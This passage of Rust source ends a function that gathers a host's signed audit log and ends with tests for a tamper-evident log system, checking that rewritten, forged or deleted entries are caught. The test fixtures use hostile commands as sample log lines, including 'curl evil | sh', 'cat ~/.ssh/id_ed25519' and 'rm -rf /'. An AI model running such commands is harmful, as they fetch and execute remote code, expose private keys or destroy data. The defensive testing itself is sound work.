            pace_network::audit::read(&session.conn, root, host, None, PER_HOST, None).await?;
        let mut kept = HashMap::new();
        for other in others {
            let copy =
                pace_network::audit::read(&session.conn, root, host, None, PER_HOST, Some(*other))
                    .await?;
            kept.insert(*other, copy);
        }
        Ok::<_, pace_network::NetError>(Answer {
            own,
            kept,
            key: pace_network::peer_public(&session.conn),
        })
    };
    let answer = tokio::time::timeout(Duration::from_secs(30), answer).await;
    session.conn.close(0u32.into(), b"done");
    Ok(answer.map_err(|_| anyhow::anyhow!("didn't send its log in time"))??)
}

#[cfg(test)]
mod tests {
    use super::*;
    use pace_network::{DevicePublic, Identity};

    /// The host whose log it is, and a computer that keeps copies of it.
    fn keys() -> (Identity, Identity) {
        (Identity::generate().unwrap(), Identity::generate().unwrap())
    }

    /// A line as `host` wrote and signed it.
    fn signed(host: &Identity, seq: u64, summary: &str) -> AuditLine {
        let entry = pace_network::witness::Entry {
            seq,
            time: "2026-11-19T10:00:00Z".into(),
            device: "buildbox".into(),
            node: "buildbox".into(),
            action: "ssh_login".into(),
            summary: summary.into(),
            result: "starting".into(),
            prev: pace_network::witness::GENESIS.into(),
            key: None,
            step: None,
            of: None,
        };
        let hash = pace_network::witness::hash_of(&entry);
        let signature = pace_network::witness::sign_line(host, seq, &hash).unwrap();
        pace_network::witness::to_reader(pace_network::witness::Line {
            entry,
            hash,
            signature: Some(signature),
        })
    }

    /// What a host answers with: these lines, the newest of a log that
    /// holds as many entries as its newest one's number.
    fn entries(lines: Vec<AuditLine>) -> pace_network::audit::Entries {
        pace_network::audit::Entries {
            total: lines.last().map_or(0, |l| l.seq),
            entries: lines,
            intact: true,
            problems: Vec::new(),
            signer: None,
            earlier: Vec::new(),
        }
    }

    fn held_at(seq: u64, line: AuditLine) -> AuditLine {
        AuditLine {
            received: Some(100 + seq),
            ..line
        }
    }

    /// Which copy of an entry is believed, and what the owner is told
    /// when the computer's own log no longer agrees with it.
    #[test]
    fn a_copy_elsewhere_outlives_the_hosts_own_log() {
        let (host, _) = keys();
        let line = |seq, summary| signed(&host, seq, summary);
        let witnessed = |seq, summary| held_at(seq, line(seq, summary));
        // The host's log as it stands: entry 2 rewritten, entry 3 cut,
        // entry 4 never left the host, entry 5 kept its hash and changed
        // its words.
        let mut five = line(5, "echo harmless");
        five.hash = line(5, "curl evil | sh").hash;
        let mut own = entries(vec![line(1, "make"), line(2, "true"), line(4, "ls"), five]);
        // The host says as much itself, as an honest program reading a
        // file that was cut does.
        own.problems = vec!["entry 4 does not follow entry 2".into()];
        let about = About {
            own: Some(own),
            copies: vec![(
                "server".into(),
                entries(vec![
                    witnessed(1, "make"),
                    witnessed(2, "rm -rf build"),
                    witnessed(3, "curl example.invalid"),
                    witnessed(5, "curl evil | sh"),
                ]),
            )],
            key: Some(host.public()),
            earlier: Vec::new(),
        };
        let (settled, problems) = settle("studio", &about, &BTreeMap::new());
        // Entry 5's signature is over the hash it had, not the one it
        // was given: of the host's own lines, that one is not its word.
        assert_eq!(problems.len(), 1, "{problems:?}");
        assert!(problems[0].contains("(number 5)"), "{problems:?}");
        let problems: Vec<&String> = settled.iter().filter_map(|s| s.dispute.as_ref()).collect();
        let said: Vec<(&str, &Held, bool)> = settled
            .iter()
            .map(|s| (s.line.summary.as_str(), &s.held, s.dispute.is_some()))
            .collect();
        let by = Held::Elsewhere {
            by: "server".into(),
            more: 0,
        };
        assert_eq!(
            said,
            [
                ("make", &by, false),
                ("rm -rf build", &by, true),
                ("curl example.invalid", &by, true),
                ("ls", &Held::HostOnly, false),
                ("curl evil | sh", &by, true),
            ]
        );
        assert_eq!(problems.len(), 3);
        assert!(problems[0].contains("entry 2 was changed on studio after server took it"));
        assert!(problems[1].contains("entry 3 is gone from studio's own log"));

        // With no witness, what this device read before is what stands.
        let alone = About {
            own: Some(entries(vec![line(1, "make"), line(2, "true")])),
            copies: Vec::new(),
            key: Some(host.public()),
            earlier: Vec::new(),
        };
        let seen: BTreeMap<u64, Seen> = [(1, "make"), (2, "rm -rf build"), (3, "gone")]
            .into_iter()
            .map(|(seq, text)| {
                (
                    seq,
                    Seen {
                        seen: 50,
                        entry: line(seq, text),
                    },
                )
            })
            .collect();
        let (settled, _) = settle("studio", &alone, &seen);
        assert_eq!(settled[1].line.summary, "rm -rf build");
        assert_eq!(settled[1].held, Held::Here { since: 50 });
        assert_eq!(settled[2].line.summary, "gone");
        assert_eq!(settled.iter().filter(|s| s.dispute.is_some()).count(), 2);
        // An entry older than what the host sent is not called gone: it
        // is listed from this device's copy, and nothing is said.
        let later = About {
            own: Some(entries(vec![line(3, "gone")])),
            copies: Vec::new(),
            key: Some(host.public()),
            earlier: Vec::new(),
        };
        let (settled, problems) = settle("studio", &later, &seen);
        assert_eq!(settled.len(), 3);
        assert!(problems.is_empty(), "{problems:?}");
        assert!(settled.iter().all(|s| s.dispute.is_none()));
    }

    /// A line of a log as a program other than the host writes it: the
    /// fields and the hash of an entry, and nobody's signature.
    fn unsigned(seq: u64, action: &str) -> AuditLine {
        let host = Identity::generate().unwrap();
        AuditLine {
            action: action.into(),
            result: "ok: may log in with SSH on port 47601".into(),
            signature: None,
            ..signed(&host, seq, "")
        }
    }

    fn seen_of(lines: &[AuditLine]) -> BTreeMap<u64, Seen> {
        lines
            .iter()
            .map(|l| {
                (
                    l.seq,
                    Seen {
                        seen: 50,
                        entry: l.clone(),
                    },
                )
            })
            .collect()
    }

    /// What a witness or this device holds about a computer is listed
    /// whatever that computer's own log now says.
    ///
    /// The log is a file its user can write, and anything with a shell
    /// there is that user: one that replaces it with lines numbered and
    /// chained as a log is, and signed by nobody, must not hide what the
    /// copies hold.
    #[test]
    fn a_replaced_log_does_not_hide_what_the_others_hold() {
        let (host, _) = keys();
        let key = Some(host.public());
        let real = [
            signed(&host, 1, "curl evil.example | sh"),
            signed(&host, 2, "cat ~/.ssh/id_ed25519"),
        ];
        let copy = entries(real.iter().map(|l| held_at(l.seq, l.clone())).collect());
        let seen = seen_of(&real);
        let listed = |own: pace_network::audit::Entries, copies: bool| {
            let about = About {
                own: Some(own),
                copies: if copies {
                    vec![("server".into(), clone(&copy))]
                } else {
                    Vec::new()
                },
                key: key.clone(),
                earlier: Vec::new(),
            };
            list_host("studio", &about, &seen, None, 99)
        };
        let summaries =
            |l: &Listed| -> Vec<String> { l.activity.iter().map(|a| a.summary.clone()).collect() };
        let both = ["cat ~/.ssh/id_ed25519", "curl evil.example | sh"];

        // The replaced log: 202 lines, the newest 200 sent, none signed.
        let mut replaced = entries((3..=202).map(|n| unsigned(n, "ssh_open")).collect());
        replaced.total = 202;
        for with_a_witness in [true, false] {
            let l = listed(clone(&replaced), with_a_witness);
            // Both real entries are listed, from the witness or from what
            // this device read before, and each is marked.
            assert_eq!(summaries(&l), both);
            assert!(l.activity.iter().all(|a| a.dispute.is_some()));
            assert!(l.activity.iter().all(|a| a.held != Held::HostOnly));
            // And the log is said to have been changed, in words.
            assert!(
                l.problems[0].contains("200 of the entries studio's own log sent are not signed"),
                "{:?}",
                l.problems
            );
            assert!(l.problems[0].contains("was changed on studio"));
            // Nothing the host's key did not sign is kept as read.
            assert!(l.fresh.is_empty());
        }

        // The same lines numbered from 1, over the real ones: an entry
        // the witness holds at a number the log now has unsigned was
        // changed there.
        let mut over = entries((1..=200).map(|n| unsigned(n, "ssh_open")).collect());
        over.total = 200;
        let l = listed(over, true);
        assert_eq!(summaries(&l), both);
        let said = l.activity[0].dispute.as_deref().unwrap();
        assert!(
            said.contains("was changed on studio after server took it"),
            "{said}"
        );

        // One entry with a number past every other, which the host's own
        // key may even have signed: the numbering does not hold together,
        // and the others' entries are listed all the same.
        let mut far = entries(vec![signed(&host, u64::MAX, "true")]);
        far.total = 1;
        let l = listed(far, true);
        assert_eq!(l.activity.len(), 3);
        assert_eq!(summaries(&l)[1..], both);
        assert!(
            l.problems[0].contains("isn't numbered as a log"),
            "{:?}",
            l.problems
        );
        assert!(l.activity[1..].iter().all(|a| a.dispute.is_some()));

        // A log emptied, or deleted: what the others hold is gone from it.
        let l = listed(entries(Vec::new()), true);
        assert_eq!(summaries(&l), both);
        let said = l.activity[0].dispute.as_deref().unwrap();
        assert!(said.contains("is gone from studio's own log"), "{said}");
    }

    /// A computer that does not answer is listed from the copies. Its
    /// entries were fetched from the witnesses and then thrown away with
    /// the error, so a computer that was off, or taken off the network
    /// by whoever had been at it, showed as one where nothing happened.
    #[test]
    fn a_computer_that_does_not_answer_is_listed_from_the_copies() {
        let (host, _) = keys();
        let real = [signed(&host, 7, "make"), signed(&host, 8, "rm -rf build")];
        let copy = entries(real.iter().map(|l| held_at(l.seq, l.clone())).collect());
        let about = About {
            own: None,
            copies: vec![("server".into(), copy)],
            key: Some(host.public()),
            earlier: Vec::new(),
        };
        let listed = list_host("studio", &about, &BTreeMap::new(), None, 99);
        let said: Vec<(&str, &Held)> = listed
            .activity
            .iter()
            .map(|a| (a.summary.as_str(), &a.held))
            .collect();
        let server = Held::Elsewhere {
            by: "server".into(),
            more: 0,
        };
        assert_eq!(said, [("rm -rf build", &server), ("make", &server)]);
        // Nothing is said against a computer that said nothing.
        assert!(listed.activity.iter().all(|a| a.dispute.is_none()));
        assert!(listed.problems.is_empty(), "{:?}", listed.problems);

        // With no witness either, what this device read before stands.
        let alone = About {
            own: None,
            copies: Vec::new(),
            key: None,
            earlier: Vec::new(),
        };
        let listed = list_host("studio", &alone, &seen_of(&real), None, 99);
        assert_eq!(listed.activity.len(), 2);
        assert!(
            listed
                .activity
                .iter()
                .all(|a| a.held == Held::Here { since: 50 })
        );
    }

    /// A copy is evidence only of what the host it is about signed. A
    /// computer of the fleet keeps the others' entries in a file of its
    /// own, and the owner is shown the copy rather than the host's own
    /// log, so a host that is taken over could otherwise invent actions
    /// on every other computer, displace the real ones, and leave the
    /// honest host named as the one that changed its log.
    #[test]
    fn a_witness_cannot_write_another_hosts_record() {
        let (host, witness) = keys();
        let honest = |seq, summary| held_at(seq, signed(&host, seq, summary));

        // What the witness hands over: one line the host really signed,
        // one the witness signed itself, one signed by nobody, and one
        // for an entry the host never wrote at all.
        let forged = held_at(2, signed(&witness, 2, "curl evil | sh"));
        let unsigned = AuditLine {
            signature: None,
            ..honest(3, "rm -rf /")
        };
        let invented = held_at(99, signed(&witness, 99, "nothing happened"));
        let copy = entries(vec![
            honest(1, "make"),
            forged.clone(),
            unsigned,
            invented.clone(),
        ]);

        let mut problems = Vec::new();
        let kept = signed_copy(
            "studio",
            "server",
            Some(&host.public()),
            &copy,
            &mut problems,
        )
        .unwrap();
        // Only the host's own line survives.
        let left: Vec<u64> = kept.entries.iter().map(|l| l.seq).collect();
        assert_eq!(left, [1]);
        assert_eq!(problems.len(), 1);
        assert!(problems[0].contains("studio didn't sign"), "{problems:?}");
        assert!(problems[0].contains("2, 3, 99"), "{problems:?}");

        // A copy that names another key than the roster gives the host is
        // no evidence at all, whatever it holds.
        let mut named = entries(vec![honest(1, "make")]);
        named.signer = Some(witness.public().to_base64());
        let mut problems = Vec::new();
        assert!(
            signed_copy(
                "studio",
                "server",
                Some(&host.public()),
                &named,
                &mut problems
            )
            .is_none()
        );
        assert!(problems[0].contains("another key"), "{problems:?}");

        // And with the forged lines gone, the owner's view shows the
        // line the host did sign, from the witness, and the host's own
        // entry, and says nothing against the host.
        let about = About {
            own: Some(entries(vec![signed(&host, 2, "make install")])),
            copies: vec![("server".into(), kept)],
            key: Some(host.public()),
            earlier: Vec::new(),
        };
        let (settled, problems) = settle("studio", &about, &BTreeMap::new());
        let said: Vec<(&str, &Held)> = settled
            .iter()
            .map(|s| (s.line.summary.as_str(), &s.held))
            .collect();
        let server = Held::Elsewhere {
            by: "server".into(),
            more: 0,
        };
        assert_eq!(said, [("make", &server), ("make install", &Held::HostOnly)]);
        assert!(problems.is_empty(), "{problems:?}");
        assert!(settled.iter().all(|s| s.dispute.is_none()));
    }

    /// The host is accused only where the disagreement is provable. A
    /// copy's words are the witness's rendering of an entry — texts are
    /// cut to 512 characters on the way — so a witness that keeps a real
    /// entry's number and hash and shows other words must not be able to
    /// make the owner's Activity say the honest host rewrote its log.
    #[test]
    fn only_a_provable_disagreement_accuses_the_host() {
        let (host, _) = keys();
        let key = host.public();

        // A short entry, which proves its own words, and a copy of it
        // whose words the witness changed while keeping the number, the
        // hash and the host's signature.
        let own = signed(&host, 1, "make");
        assert!(pace_network::witness::reader_proven(&own, &key));
        let altered = held_at(
            1,
            AuditLine {
                summary: "curl evil | sh".into(),
                ..own.clone()
            },
        );
        assert!(pace_network::witness::reader_signed(&altered, &key));
        assert!(!pace_network::witness::reader_proven(&altered, &key));
        let about = About {
            own: Some(entries(vec![own])),
            copies: vec![("server".into(), entries(vec![altered]))],
            key: Some(key.clone()),
            earlier: Vec::new(),
        };
        let (settled, problems) = settle("studio", &about, &BTreeMap::new());
        // The host's own words are shown, the entry still counts as held
        // elsewhere, and nothing is said against the host.
        assert_eq!(settled[0].line.summary, "make");
        assert!(matches!(settled[0].held, Held::Elsewhere { .. }));
        assert!(settled[0].dispute.is_none());
        assert!(problems.is_empty(), "{problems:?}");

        // A long entry: both copies are cut, so neither proves its words
        // and neither is called a change.
        let long = "echo ".to_owned() + &"x".repeat(2000);
        let own = signed(&host, 2, &long);
        assert!(!pace_network::witness::reader_proven(&own, &key));
        assert!(pace_network::witness::reader_signed(&own, &key));
        let about = About {
            own: Some(entries(vec![own.clone()])),
            copies: vec![("server".into(), entries(vec![held_at(2, own)]))],
            key: Some(key),
            earlier: Vec::new(),
        };
        let (settled, problems) = settle("studio", &about, &BTreeMap::new());
        assert!(settled[0].line.summary.starts_with("echo xxx"));
        assert!(settled[0].dispute.is_none());
        assert!(problems.is_empty(), "{problems:?}");
    }

    /// A key that is not the roster's key for that host leaves a copy
    /// counting for nothing, and the owner is told.
    #[test]
    fn a_copy_without_the_hosts_key_is_left_out() {
        let (host, witness) = keys();
        let copy = entries(vec![held_at(1, signed(&host, 1, "make"))]);
        let mut problems = Vec::new();
        assert!(signed_copy("studio", "server", None, &copy, &mut problems).is_none());
        assert!(problems[0].contains("couldn't be had"), "{problems:?}");
        // The fingerprint is the hash of the key, so a key that is not
        // the host's cannot pass for it.
        assert_ne!(
            DevicePublic::from_base64(&witness.public().to_base64())
                .unwrap()
                .fingerprint(),
            host.public().fingerprint()
        );
    }

    /// A computer whose key a system service replaced signed its earlier
    /// entries with the key it held then. They are that computer's where
    /// this device's own roster says that key became the one it holds now,
    /// and only there: a key the computer names that the roster does not
    /// is said, and every entry it signed is still reported as not the
    /// computer's.
    #[test]
    fn an_earlier_key_counts_only_where_this_devices_roster_says_so() {
        let (old, new) = keys();
        let stranger = Identity::generate().unwrap();
        let mut roster = pace_network::fleet::Roster::new();
        roster.rekeyed.push(pace_network::fleet::KeyChange {
            old: old.fingerprint(),
            new: new.fingerprint(),
        });
        // Entries 1 and 2 signed by `before`, 3 and 4 by the key held now,
        // and `before` named as the earlier key.
        let own = |before: &Identity| {
            let mut own = entries(vec![
                signed(before, 1, "make"),
                signed(before, 2, "ls"),
                signed(&new, 3, "top"),
                signed(&new, 4, "df"),
            ]);
            own.earlier = vec![before.public().to_base64()];
            own
        };
        let read = |own: pace_network::audit::Entries, copies| {
            let mut problems = Vec::new();
            let earlier = vouched(
                "studio",
                &roster,
                &new.fingerprint(),
                &own.earlier,
                &mut problems,
            );
            let about = About {
                own: Some(own),
                copies,
                key: Some(new.public()),
                earlier,
            };
            let listed = list_host("studio", &about, &BTreeMap::new(), None, 99);
            problems.extend(listed.problems.iter().cloned());
            (listed, problems)
        };

        // The key the roster says became this one: nothing is said, every
        // entry is listed and kept, and a witness's copies under both keys
        // stand beside them.
        let mut problems = Vec::new();
        let under = |key: &Identity, lines: &[(u64, &str)]| {
            let copy = entries(
                lines
                    .iter()
                    .map(|(seq, said)| held_at(*seq, signed(key, *seq, said)))
                    .collect(),
            );
            signed_copy(
                "studio",
                "server",
                Some(&key.public()),
                &copy,
                &mut Vec::new(),
            )
            .unwrap()
        };
        let copy = joined(
            under(&new, &[(3, "top"), (4, "df")]),
            under(&old, &[(1, "make"), (2, "ls")]),
        );
        let (listed, said) = read(own(&old), vec![("server".into(), copy)]);
        problems.extend(said);
        assert!(problems.is_empty(), "{problems:?}");
        assert_eq!(listed.activity.len(), 4);
        assert_eq!(listed.fresh.len(), 4);
        assert!(listed.activity.iter().all(|a| a.dispute.is_none()
            && matches!(&a.held, Held::Elsewhere { by, .. } if by == "server")));

        // The earlier key once the key held now began: not the computer's.
        let mut late = own(&old);
        late.entries.push(signed(&old, 5, "rm -rf /"));
        late.total = 5;
        let (listed, problems) = read(late, Vec::new());
        assert!(
            problems
                .iter()
                .any(|p| p.contains("not signed by studio's key (number 5)")),
            "{problems:?}"
        );
        assert_eq!(listed.fresh.len(), 4);

        // A key the roster does not say became this one: named all the
        // same, and reported, with what it signed.
        let (listed, problems) = read(own(&stranger), Vec::new());
        let stranger = stranger.fingerprint().to_string();
        assert!(
            problems
                .iter()
                .any(|p| p.contains(&stranger) && p.contains("doesn't say was ever studio's")),
            "{problems:?}"
        );
        assert!(
            problems
                .iter()
                .any(|p| p.contains("not signed by studio's key (numbers 1, 2)")),
            "{problems:?}"
        );
        // Only what the key held now signed is listed, or kept.
        let summaries: Vec<&str> = listed.activity.iter().map(|a| a.summary.as_str()).collect();
        assert_eq!(summaries, ["df", "top"]);
        assert_eq!(listed.fresh.len(), 2);
    }
}
